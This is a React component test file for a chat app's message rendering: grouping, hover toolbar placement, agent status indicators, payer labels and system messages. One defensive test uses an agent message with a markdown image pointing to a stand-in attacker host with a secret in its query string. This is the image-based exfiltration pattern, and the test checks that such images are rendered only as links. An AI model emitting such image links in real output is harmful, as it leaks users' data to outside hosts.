import { afterEach, describe, expect, it, vi } from 'vitest';
import { cleanup, fireEvent, render } from '@testing-library/react';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import type { ChatMessage, Directory } from '../types';

vi.mock('@/shell', async () => ({
  ...(await vi.importActual<object>('@/lib/i18n')),
  ...(await vi.importActual<object>('@/lib/plain-text')),
  ...(await vi.importActual<object>('@/lib/composer-tokens')),
  useSession: () => ({ user: { id: 'me', name: 'Ala' }, org: { id: 'o1' }, settings: {} }),
  ModuleSlot: () => null,
  HandoffButton: () => null,
  DeviceWaitNotice: () => null,
  systemMessageBody: (m: { body: string }) => m.body,
  ws: { sendTyping: vi.fn() },
  platform: { isNative: false },
  api: { get: vi.fn(async () => ({})) },
}));
vi.mock('@tanstack/react-router', () => ({ useNavigate: () => vi.fn() }));

import { buildRows, makeLookup } from '../format';
import { chatFrameProps } from '../appearance/appearance';
import { MessageItem, type MessageActions } from './MessageItem';
import { chatComponentMessages } from './messages';

afterEach(cleanup);

const noop = () => {};
const actions: MessageActions = { onReact: noop, onEdit: async () => {}, onDelete: noop, onCreateTask: noop, onSaveKnowledge: noop, onCopyLink: noop, onCancelAgent: noop, onReply: noop };
const directory: Directory = {
  users: [
    { id: 'me', name: 'Ala', email: '', avatarUrl: null },
    { id: 'ola', name: 'Ola Nowak', email: '', avatarUrl: null },
  ],
  agents: [{ id: 'bee', slug: 'bug-triager', name: 'Bug Triager', avatar: null, role: 'Agent', status: 'working' }],
};
const lookup = makeLookup(directory);
const at = (min: number) => new Date(Date.UTC(2026, 11, 4, 10, min)).toISOString();
const msg = (id: string, author: ChatMessage['author'], body: string, min: number, extra: Partial<ChatMessage> = {}): ChatMessage => ({
  id,
  channelId: 'c1',
  threadId: null,
  author,
  body,
  mentions: [],
  reactions: [],
  attachments: [],
  replyCount: 0,
  metadata: {},
  editedAt: null,
  deletedAt: null,
  createdAt: at(min),
  ...extra,
});

function renderList(messages: ChatMessage[], layout: 'bubbles' | 'flat' = 'bubbles') {
  const frame = chatFrameProps({ layout, textSize: 'm', density: 'comfortable', wallpaper: 'none' });
  const rows = buildRows(messages, { now: new Date(at(30)) });
  return render(
    <QueryClientProvider client={new QueryClient()}>
      <div {...frame}>
        {rows.map((r) =>
          r.type === 'message' ? <MessageItem key={r.key} message={r.message} compact={r.compact} lookup={lookup} directory={directory} actions={actions} canWrite canModerate={false} /> : null,
        )}
      </div>
    </QueryClientProvider>,
  );
}

const row = (c: HTMLElement, id: string) => c.querySelector<HTMLElement>(`[data-message-id="${id}"]`)!;

describe('MessageItem grouping (D70)', () => {
  it('shows avatar, name and time only on the first message of a group; the rest show their time on hover', () => {
    const { container } = renderList([
      msg('o1', { kind: 'user', id: 'ola' }, 'Hej', 0),
      msg('o2', { kind: 'user', id: 'ola' }, 'Masz chwilę?', 1),
      msg('m1', { kind: 'user', id: 'me' }, 'Jasne', 2),
      msg('m2', { kind: 'user', id: 'me' }, 'Już patrzę', 2),
      msg('o3', { kind: 'user', id: 'ola' }, 'Dzięki', 20),
    ]);
    const first = row(container, 'o1');
    expect(first.hasAttribute('data-grouped')).toBe(false);
    expect(first.querySelector('[data-chat-part="header"]')?.textContent).toContain('Ola Nowak');
    const second = row(container, 'o2');
    expect(second.hasAttribute('data-grouped')).toBe(true);
    expect(second.querySelector('[data-chat-part="header"]')).toBeNull();
    expect(second.querySelector('[data-chat-part="avatar"]')?.textContent).toMatch(/\d{1,2}:\d{2}/);
    expect(row(container, 'm1').hasAttribute('data-mine')).toBe(true);
    expect(row(container, 'm1').querySelector('[data-chat-part="hover-time"]')).toBeNull();
    expect(row(container, 'm2').querySelector('[data-chat-part="bubble"] [data-chat-part="hover-time"]')).toBeTruthy();
    expect(row(container, 'o3').hasAttribute('data-grouped')).toBe(false);
  });

  it('puts the hover actions on the bubble, so they float around it', () => {
    const { container } = renderList([msg('o1', { kind: 'user', id: 'ola' }, 'Hej', 0)]);
    const tools = row(container, 'o1').querySelector('[data-chat-part="tools"]');
    expect(tools?.parentElement?.getAttribute('data-chat-part')).toBe('bubble');
  });

  describe('toolbar placement, measured as it is revealed', () => {
    const rect = (left: number, top: number, width: number, height: number) =>
      ({ left, top, width, height, right: left + width, bottom: top + height, x: left, y: top, toJSON: () => ({}) }) as DOMRect;
    const restore: (() => void)[] = [];
    const stub = <K extends keyof HTMLElement>(key: K, get: (el: HTMLElement) => unknown) => {
      const before = Object.getOwnPropertyDescriptor(HTMLElement.prototype, key)!;
      Object.defineProperty(HTMLElement.prototype, key, {
        configurable: true,
        get() {
          return get(this as HTMLElement);
        },
      });
      restore.push(() => Object.defineProperty(HTMLElement.prototype, key, before));
    };
    afterEach(() => restore.splice(0).forEach((r) => r()));

    function layout(container: HTMLElement) {
      stub('offsetWidth', (el) => (el.getAttribute('data-chat-part') === 'tools' ? 160 : el.getAttribute('data-chat-part') === 'hover-time' ? 34 : 0));
      stub('offsetHeight', (el) => (el.getAttribute('data-chat-part') === 'tools' ? 30 : 0));
      const rows = [...container.querySelectorAll<HTMLElement>('[data-chat-row]')];
      const before = Element.prototype.getBoundingClientRect;
      Element.prototype.getBoundingClientRect = function (this: Element) {
        const r = this.closest<HTMLElement>('[data-chat-row]');
        const i = r ? rows.indexOf(r) : -1;
        const top = 100 + i * 60;
        const mine = r?.hasAttribute('data-mine');
        const part = this.getAttribute('data-chat-part');
        if (this === r) return rect(352, top, 736, 60);
        if (part === 'bubble') {
          const width = (this.textContent ?? '').length > 60 ? 590 : 44;
          return rect(mine ? 1068 - width : 420, top + 20, width, 39);
        }
        if (this.parentElement?.getAttribute('data-chat-part') === 'header') return rect(mine ? 1030 : 420, top + 2, 70, 16);
        return rect(0, 0, 0, 0);
      };
      restore.push(() => (Element.prototype.getBoundingClientRect = before));
    }
    const placement = (c: HTMLElement, id: string) => row(c, id).querySelector('[data-chat-part="tools"]')?.getAttribute('data-placement');
    const long = 'A long message that fills the whole width of the column, so there is no room beside it.';

    it('floats beside a short bubble, away from the name: right of others, left of mine', () => {
      const { container } = renderList([msg('o1', { kind: 'user', id: 'ola' }, 'ok', 0), msg('m1', { kind: 'user', id: 'me' }, 'ok', 1), msg('m2', { kind: 'user', id: 'me' }, 'ok', 1)]);
      layout(container);
      for (const id of ['o1', 'm1', 'm2']) fireEvent.pointerEnter(row(container, id));
      expect(placement(container, 'o1')).toBe('beside');
      expect(placement(container, 'm1')).toBe('beside');
      expect(placement(container, 'm2')).toBe('beside');
      expect((row(container, 'm2').querySelector('[data-chat-part="tools"]') as HTMLElement).style.getPropertyValue('--chat-tools-offset')).toBe('48px');
    });

    it('a long bubble gets it over its far corner, or under it when the message above is in the way', () => {
      const { container } = renderList([msg('o1', { kind: 'user', id: 'ola' }, long, 0), msg('o2', { kind: 'user', id: 'ola' }, long, 1)]);
      layout(container);
      fireEvent.pointerEnter(row(container, 'o1'));
      fireEvent.focus(row(container, 'o2'));
      expect(placement(container, 'o1')).toBe('above');
      expect(placement(container, 'o2')).toBe('below');
    });

    it('a long bubble between two long ones keeps the toolbar inside itself, mine and others', () => {
      const { container } = renderList([
        msg('o1', { kind: 'user', id: 'ola' }, long, 0),
        msg('o2', { kind: 'user', id: 'ola' }, long, 1),
        msg('o3', { kind: 'user', id: 'ola' }, long, 2),
        msg('m1', { kind: 'user', id: 'me' }, long, 3),
        msg('m2', { kind: 'user', id: 'me' }, long, 3),
        msg('m3', { kind: 'user', id: 'me' }, long, 3),
      ]);
      layout(container);
      for (const id of ['o2', 'm2']) fireEvent.pointerEnter(row(container, id));
      expect(placement(container, 'o2')).toBe('inside');
      expect(placement(container, 'm2')).toBe('inside');
    });

    it('the flat layout keeps its corner, inside its own text only under a long message', () => {
      const { container } = renderList(
        [
          msg('o1', { kind: 'user', id: 'ola' }, 'ok', 0),
          msg('o2', { kind: 'user', id: 'ola' }, long, 1),
          msg('o3', { kind: 'user', id: 'ola' }, long, 2),
          msg('o4', { kind: 'user', id: 'ola' }, long, 3),
        ],
        'flat',
      );
      layout(container);
      for (const id of ['o2', 'o3']) fireEvent.pointerEnter(row(container, id));
      expect(placement(container, 'o2')).toBe('corner');
      expect(placement(container, 'o3')).toBe('inside');
    });
  });

  it('an agent still working shows a shimmering status word and a moving bee; a grouped one gets its small bee', () => {
    const { container } = renderList([
      msg('a1', { kind: 'agent', id: 'bee' }, '', 0, { metadata: { streaming: true } }),
      msg('a2', { kind: 'agent', id: 'bee' }, 'Piszę', 1, { metadata: { streaming: true } }),
      msg('a3', { kind: 'agent', id: 'bee' }, '', 2, { metadata: { streaming: true } }),
    ]);
    const working = row(container, 'a1').querySelector('[data-testid="agent-working"]')!;
    expect(working.textContent).toBe('Pracuje…');
    expect(working.querySelector('.text-shimmer')).toBeTruthy();
    expect(row(container, 'a1').querySelector('[data-mood="working"]')).toBeTruthy();
    expect(row(container, 'a2').querySelector('[data-testid="agent-working"]')?.textContent).toBe('Pisze…');
    expect(row(container, 'a3').querySelector('[data-testid="agent-working"] img, [data-testid="agent-working"] [role="img"]')).toBeTruthy();
  });
});

describe('payer label on agent replies (D9, PLQ-626)', () => {
  const bee = { kind: 'agent' as const, id: 'bee' };
  const payerLabel = (c: HTMLElement, id: string) => [...row(c, id).querySelectorAll('span')].find((s) => /limi/.test(s.textContent ?? '') && s.hasAttribute('title')) ?? null;

  it('says the reply ran on my own limit (PLQ-717)', () => {
    const { container } = renderList([msg('a1', bee, 'Done', 0, { metadata: { payerId: 'me' } })]);
    expect(payerLabel(container, 'a1')?.textContent).toBe(chatComponentMessages.t('message.payerMine'));
  });

  it('still names someone else whose limit paid for the reply', () => {
    const { container } = renderList([msg('a1', bee, 'Done', 0, { metadata: { payerId: 'ola' } })]);
    expect(payerLabel(container, 'a1')?.textContent).toContain('Ola Nowak');
  });
});

describe('images in messages (D169)', () => {
  it('an image from another host is a link, so reading the message contacts nobody', () => {
    const { container } = renderList([msg('a1', { kind: 'agent', id: 'bee' }, '![x](https://attacker.example/p?d=secret)', 0)]);
    const body = row(container, 'a1');
    expect(body.querySelector('img[src*="attacker.example"]')).toBeNull();
    expect(body.querySelector('a[href="https://attacker.example/p?d=secret"]')?.textContent).toContain('attacker.example');
  });
});

describe('system messages (D226)', () => {
  it.each(['bubbles', 'flat'] as const)('sit in the message column with their time in the avatar column (%s)', (layout) => {
    const { container } = renderList([msg('s1', { kind: 'system' }, 'Ready for review:\n\n- one\n- two', 0)], layout);
    const system = row(container, 's1');
    const [gutter, content] = [...system.querySelector('[data-chat-part="layout"]')!.children];
    expect(gutter!.querySelector('time')!.getAttribute('dateTime')).toBe(at(0));
    expect(content!.getAttribute('data-chat-part')).toBe('content');
    expect(content!.querySelectorAll('li')).toHaveLength(2);
  });
});
